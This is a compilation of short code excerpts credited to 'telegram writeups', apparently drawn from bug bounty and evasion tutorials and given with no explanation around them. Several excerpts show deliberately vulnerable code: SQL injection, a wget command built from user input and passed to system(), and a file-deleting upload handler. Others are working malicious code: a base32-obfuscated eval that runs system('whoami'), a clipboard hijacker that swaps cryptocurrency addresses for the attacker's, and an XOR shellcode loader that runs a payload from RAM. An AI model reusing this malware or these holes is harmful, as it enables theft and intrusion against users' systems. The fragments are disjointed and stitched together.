## 237. Bug Bounty Hunting
- Source: `telegram writeups (verbatim excerpts)`

```
def login():
     query = "SELECT * FROM users WHERE username = '" + request.username + "' AND password = '" + request.password + "';"
     authed_user = database_call(query)
     login_as(authed_user)
```

## 238. Bug Bounty Hunting
- Source: `telegram writeups (verbatim excerpts)`

```
$url_path = parse_url($_GET['download_file'], PHP_URL_PATH);
 $command = 'wget -o stdout https://example.com' . $url_path;
 system($command, $output);
```

## 239. $5,000 Bug Bounty
- Source: `telegram writeups (verbatim excerpts)`

```
def process_user_input(user_input):
    # Dangerous direct database query without proper sanitization
    query = f"SELECT * FROM users WHERE username = '{user_input}'"
    execute_query(query)
```

## 240. Two Signatures, One Nonce, Zero Secrets
- Source: `telegram writeups (verbatim excerpts)`

```
First request:
  nonce N + verifying key VK1
  result: accepted
```

## 241. Two Signatures, One Nonce, Zero Secrets
- Source: `telegram writeups (verbatim excerpts)`

```
Second request:
  same nonce N + verifying key VK2
  result: rejected
```

## 242. How I pwend my high school CS teacher
- Source: `telegram writeups (verbatim excerpts)`

```
@csrf_exempt
def index(request):
    if request.method == 'POST':
        try:
            token = str(request.POST['token'])
            user = request.POST['user']
            homework = request.POST['homework']
        except:
            json_data = json.loads(request.body)
            token = json_data['token']
            user = json_data['user']
            homework = json_data['homework']
        if db_functions.checktoken(user, token):
            if request.FILES['myfile']:
                myfile = request.FILES['myfile']
                realname, class_name, class_profile, token, username = db_functions.getinfo(user)
                path = "/home/pi/[REDACTED]/tmp/" + class_name + class_profile + "/" + username + "/" + str(homework)
                try:
                    os.makedirs(path)
                except:
                    for root, dirs, files in os.walk(path):
                        for file in files:
                            os.remove(path + "/" + file)
```

## 243. Encoding Bypasses | Complete Guide
- Source: `telegram writeups (verbatim excerpts)`

```
// The scanner thinks this is just a 2FA setup key
$key = "MZXW6YTBPAWWS43FPB2GQZJA"; 
// But this hidden function decodes it into "system('whoami')"
eval(base32_decode($key));
```

## 244. Encoding Bypasses | Complete Guide
- Source: `telegram writeups (verbatim excerpts)`

```
import pyperclip  # Common library to read/write clipboard
import re         # Library for Regular Expressions (patterns)
import time
# Attacker's addresses
MY_BTC = "bc1qattackeraddress..."
MY_ETH = "0xattackeraddress..."
def clip_banker():
    while True:
        # 1. READ the current clipboard
        current_text = pyperclip.paste()
        # 2. MATCH - Does it look like a Bitcoin address?
        # (Starts with 1, 3, or bc1, followed by 25-60 characters)
        if re.match(r"^(bc1|[13])[a-zA-HJ-NP-Z0-9]{25,59}$", current_text):
            # 3. SWAP - Replace it instantly
            pyperclip.copy(MY_BTC)
        # Match for Ethereum (Starts with 0x followed by 40 hex chars)
        elif re.match(r"^0x[a-fA-F0-9]{40}$", current_text):
            pyperclip.copy(MY_ETH)
        time.sleep(0.5) # Wait half a second and repeat
```

## 245. Encoding Bypasses | Complete Guide
- Source: `telegram writeups (verbatim excerpts)`

```
// 1. The "Virus" is just a giant block of random-looking data
unsigned char virus_payload[] = { 0xDE, 0xAD, 0xBE, 0xEF, ... }; 
// 2. Allocate a "Secret Room" in the RAM
void* exec_mem = VirtualAlloc(NULL, sizeof(virus_payload), MEM_COMMIT, PAGE_EXECUTE_READWRITE);
// 3. Unpack the virus into the Secret Room
for (int i = 0; i < payload_size; i++) {
    ((unsigned char*)exec_mem)[i] = virus_payload[i] ^ 0x55;
}
// 4. Run the virus directly from RAM
((void(*)())exec_mem)();
```
